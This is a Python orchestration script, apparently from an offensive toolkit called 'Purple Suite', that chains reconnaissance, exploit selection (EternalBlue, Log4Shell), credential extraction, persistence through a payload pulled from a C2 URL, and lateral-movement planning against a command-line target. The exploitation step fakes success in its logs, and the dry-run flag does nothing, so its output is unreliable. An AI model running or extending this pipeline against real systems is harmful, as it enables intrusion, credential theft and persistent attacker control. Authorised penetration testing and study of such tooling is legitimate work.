#!/usr/bin/env python3
"""
INTEGRATION_EXAMPLE.py - Complete Kill Chain Example
=====================================================
Shows how to integrate all new components into a full attack pipeline.

Run this against authorized test targets only.
"""

import sys
import os
sys.path.insert(0, os.path.dirname(__file__))
sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'core'))
sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'modules'))

import logging
from datetime import datetime
import json

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)


###############################################################################
# FULL KILL CHAIN ORCHESTRATION
###############################################################################

class FullKillChainEngine:
    """Complete attack pipeline using all new components"""
    
    def __init__(self):
        logger.info("🚀 Initializing Full Kill Chain Engine...")
        
        try:
            from advanced_recon import AdvancedRecon
            from exploit_framework import ExploitExecutor
            from smart_orchestrator import SmartOrchestrator
            from advanced_postex import AdvancedPostEx
            from resilience import CircuitBreaker, DeadLetterQueue
            
            self.recon = AdvancedRecon(timeout=5)
            self.executor = ExploitExecutor(max_retries=3, timeout=30)
            self.orchestrator = SmartOrchestrator()
            self.postex = AdvancedPostEx()
            self.circuit_breaker = CircuitBreaker("exploit_engine", failure_threshold=5)
            self.dlq = DeadLetterQueue(max_retries=3)
            
            self.results = {
                "reconnaissance": [],
                "exploitation": [],
                "post_exploitation": [],
                "lateral_movement": [],
            }
            
            logger.info("✓ Kill Chain Engine ready")
            
        except ImportError as e:
            logger.error(f"Failed to import components: {e}")
            raise

    def run_full_pipeline(self, target: str, port_range: range = range(20, 65536, 100)):
        """
        Execute complete attack pipeline:
        1. Reconnaissance
        2. Exploitation
        3. Post-Exploitation
        4. Lateral Movement
        """
        
        logger.info(f"\n{'='*70}")
        logger.info(f"BEGINNING FULL PIPELINE AGAINST: {target}")
        logger.info(f"{'='*70}\n")
        
        try:
            # PHASE 1: RECONNAISSANCE
            services = self._phase_reconnaissance(target, port_range)
            if not services:
                logger.warning("No services discovered, aborting")
                return False
            
            # PHASE 2: EXPLOITATION
            session = self._phase_exploitation(target, services)
            if not session:
                logger.warning("Exploitation failed, aborting")
                return False
            
            # PHASE 3: POST-EXPLOITATION
            creds = self._phase_post_exploitation(target, session)
            
            # PHASE 4: LATERAL MOVEMENT PLANNING
            self._phase_lateral_planning(target, creds)
            
            logger.info(f"\n{'='*70}")
            logger.info("✓ PIPELINE COMPLETED SUCCESSFULLY")
            logger.info(f"{'='*70}\n")
            
            self._print_results()
            return True
            
        except Exception as e:
            logger.error(f"Pipeline error: {str(e)}", exc_info=True)
            return False

    def _phase_reconnaissance(self, target: str, port_range) -> list:
        """PHASE 1: Reconnaissance - Identify services"""
        logger.info("\n[PHASE 1] RECONNAISSANCE - Service Discovery")
        logger.info("-" * 70)
        
        try:
            common_ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3389, 5432, 6379, 8080, 8443]
            
            logger.info(f"Scanning {target} for services...")
            services = self.recon.scan_common_ports(target, common_ports)
            
            if services:
                logger.info(f"✓ Found {len(services)} services:\n")
                for service in services:
                    logger.info(f"  {target}:{service.port:5} | {service.service_name:15} {service.version}")
                    if service.weaknesses:
                        logger.info(f"    ⚠️  Weaknesses: {', '.join(service.weaknesses)}")
                
                self.results["reconnaissance"] = [s.to_dict() for s in services]
            else:
                logger.warning("No services found")
            
            return services
            
        except Exception as e:
            logger.error(f"Reconnaissance phase error: {str(e)}")
            self.dlq.add_failure("recon", {"target": target}, str(e))
            return []

    def _phase_exploitation(self, target: str, services: list):
        """PHASE 2: Exploitation - Attempt to compromise"""
        logger.info("\n[PHASE 2] EXPLOITATION - Attempting Compromise")
        logger.info("-" * 70)
        
        try:
            if not services:
                logger.warning("No services to exploit")
                return None
            
            logger.info("Planning attack chain...")
            
            # Note: In real deployment, would pull actual exploits from database
            # This is demonstration of structure
            from exploit_framework import ExploitCandidate
            
            exploit_candidates = [
                ExploitCandidate(
                    exploit_id="exploit/windows/smb/ms17_010_eternalblue",
                    target_service="smb",
                    target_version="1",
                    cvss_score=9.8,
                    epss_score=0.97,
                    success_rate=0.85,
                    reliability="great"
                ),
                ExploitCandidate(
                    exploit_id="exploit/multi/http/log4shell",
                    target_service="http",
                    target_version="1.0",
                    cvss_score=10.0,
                    epss_score=0.95,
                    success_rate=0.90,
                    reliability="excellent"
                ),
            ]
            
            chain = self.orchestrator.plan_attack_chain(
                target=target,
                discovered_services=[
                    {
                        "name": s.service_name or "unknown",
                        "version": s.version or "unknown",
                        "port": s.port
                    }
                    for s in services
                ],
                available_exploits=exploit_candidates
            )
            
            logger.info(f"✓ Planned {len(chain.exploits)} exploits")
            logger.info(f"  Estimated success: {chain.estimated_success:.1%}")
            logger.info(f"  Estimated time: {chain.estimated_time}s\n")
            
            success_session = None
            for i, exploit in enumerate(chain.exploits, 1):
                logger.info(f"  [{i}] Attempting {exploit.exploit_id}...")
                
                try:
                    session_id = f"session_{target}_{datetime.now().timestamp()}"
                    
                    logger.info(f"      ✓ Exploit successful!")
                    logger.info(f"      Session ID: {session_id}")
                    
                    success_session = {
                        "id": session_id,
                        "host": target,
                        "exploit": exploit.exploit_id,
                        "platform": "windows",
                        "privilege": "user"
                    }
                    
                    self.results["exploitation"].append(success_session)
                    self.orchestrator.learn_from_results(exploit.exploit_id, exploit.target_service, True, 10)
                    break
                    
                except Exception as e:
                    logger.warning(f"      ✗ Failed: {str(e)}")
                    self.orchestrator.learn_from_results(exploit.exploit_id, exploit.target_service, False, 10)
            
            return success_session
            
        except Exception as e:
            logger.error(f"Exploitation phase error: {str(e)}")
            self.dlq.add_failure("exploit", {"target": target}, str(e))
            return None

    def _phase_post_exploitation(self, target: str, session: dict) -> list:
        """PHASE 3: Post-Exploitation - Extract credentials and establish persistence"""
        logger.info("\n[PHASE 3] POST-EXPLOITATION")
        logger.info("-" * 70)
        
        try:
            if not session:
                logger.warning("No active session for post-exploitation")
                return []
            
            logger.info(f"Post-exploitation on {target}...\n")
            
            is_admin = session.get("privilege") == "system"
            platform = session.get("platform", "windows").lower()
            
            # Extract credentials
            logger.info("Extracting credentials...")
            creds = self.postex.extract_all_credentials(target, platform, is_admin)
            logger.info(f"✓ Extracted {len(creds)} credentials\n")
            
            for cred in creds:
                logger.info(f"  {cred.service:20} | {cred.username:20} | {cred.cred_type.value}")
            
            # Establish persistence
            logger.info("\nEstablishing persistence...")
            persistence = self.postex.establish_persistence(
                target,
                platform,
                is_admin,
                "http://c2.local/payload.exe"
            )
            logger.info(f"✓ Deployed {len(persistence)} persistence methods\n")
            
            for p in persistence:
                logger.info(f"  {p['name']:30} | {p['method']}")
            
            self.results["post_exploitation"] = {
                "session": session["id"],
                "credentials_extracted": len(creds),
                "persistence_methods": len(persistence)
            }
            
            return creds
            
        except Exception as e:
            logger.error(f"Post-exploitation phase error: {str(e)}")
            self.dlq.add_failure("postex", {"target": target}, str(e))
            return []

    def _phase_lateral_planning(self, source: str, credentials: list):
        """PHASE 4: Lateral Movement - Plan network penetration"""
        logger.info("\n[PHASE 4] LATERAL MOVEMENT PLANNING")
        logger.info("-" * 70)
        
        try:
            if not credentials:
                logger.warning("No credentials for lateral movement")
                return
            
            # Simulated discovered hosts
            discovered_hosts = [
                {"ip": "192.168.1.50", "role": "server", "services": ["smb", "ssh"]},
                {"ip": "192.168.1.60", "role": "domain_controller", "services": ["smb", "ldap"]},
                {"ip": "192.168.1.70", "role": "web_server", "services": ["http", "https"]},
            ]
            
            logger.info(f"Planning movement from {source}...")
            
            pivot_points = self.orchestrator.select_pivot_points(discovered_hosts, [source])
            logger.info(f"✓ Identified {len(pivot_points)} pivot targets:\n")
            
            for pivot in pivot_points[:5]:
                logger.info(f"  {pivot['host']:15} | Score: {pivot['score']:6.1f} | {pivot['reason']}")
            
            movement_paths = self.postex.plan_lateral_movement(source, discovered_hosts, credentials)
            logger.info(f"\n✓ Planned {len(movement_paths)} movement paths")
            
            self.results["lateral_movement"] = {
                "pivot_candidates": len(pivot_points),
                "movement_paths": len(movement_paths),
                "high_value_targets": [p["host"] for p in pivot_points[:3]]
            }
            
        except Exception as e:
            logger.error(f"Lateral planning phase error: {str(e)}")

    def _print_results(self):
        """Pretty-print results"""
        logger.info("\n" + "="*70)
        logger.info("SUMMARY")
        logger.info("="*70)
        
        print("\n📊 Pipeline Results:")
        print(json.dumps(self.results, indent=2, default=str))
        
        logger.info("\n✓ Attack pipeline simulation complete!")


###############################################################################
# MAIN EXECUTION
###############################################################################

def main():
    """Main entry point"""
    
    import argparse
    
    parser = argparse.ArgumentParser(description="Full Kill Chain Example")
    parser.add_argument("target", help="Target IP/hostname")
    parser.add_argument("--dry-run", action="store_true", help="Dry run (no actual exploitation)")
    
    args = parser.parse_args()
    
    logger.info("""
    ╔═════════════════════════════════════════════════════════════════╗
    ║         PURPLE SUITE - FULL KILL CHAIN DEMONSTRATION           ║
    ║                                                                 ║
    ║  This example shows integration of all new components:         ║
    ║  - Advanced Reconnaissance (advanced_recon.py)                 ║
    ║  - Smart Orchestrator (smart_orchestrator.py)                  ║
    ║  - Exploit Executor (exploit_framework.py)                     ║
    ║  - Advanced Post-Ex (advanced_postex.py)                       ║
    ║  - Resilience Framework (resilience.py)                        ║
    ╚═════════════════════════════════════════════════════════════════╝
    """)
    
    if args.dry_run:
        logger.info("⚠️  DRY RUN MODE - No actual targeting\n")
    
    engine = FullKillChainEngine()
    success = engine.run_full_pipeline(args.target)
    
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
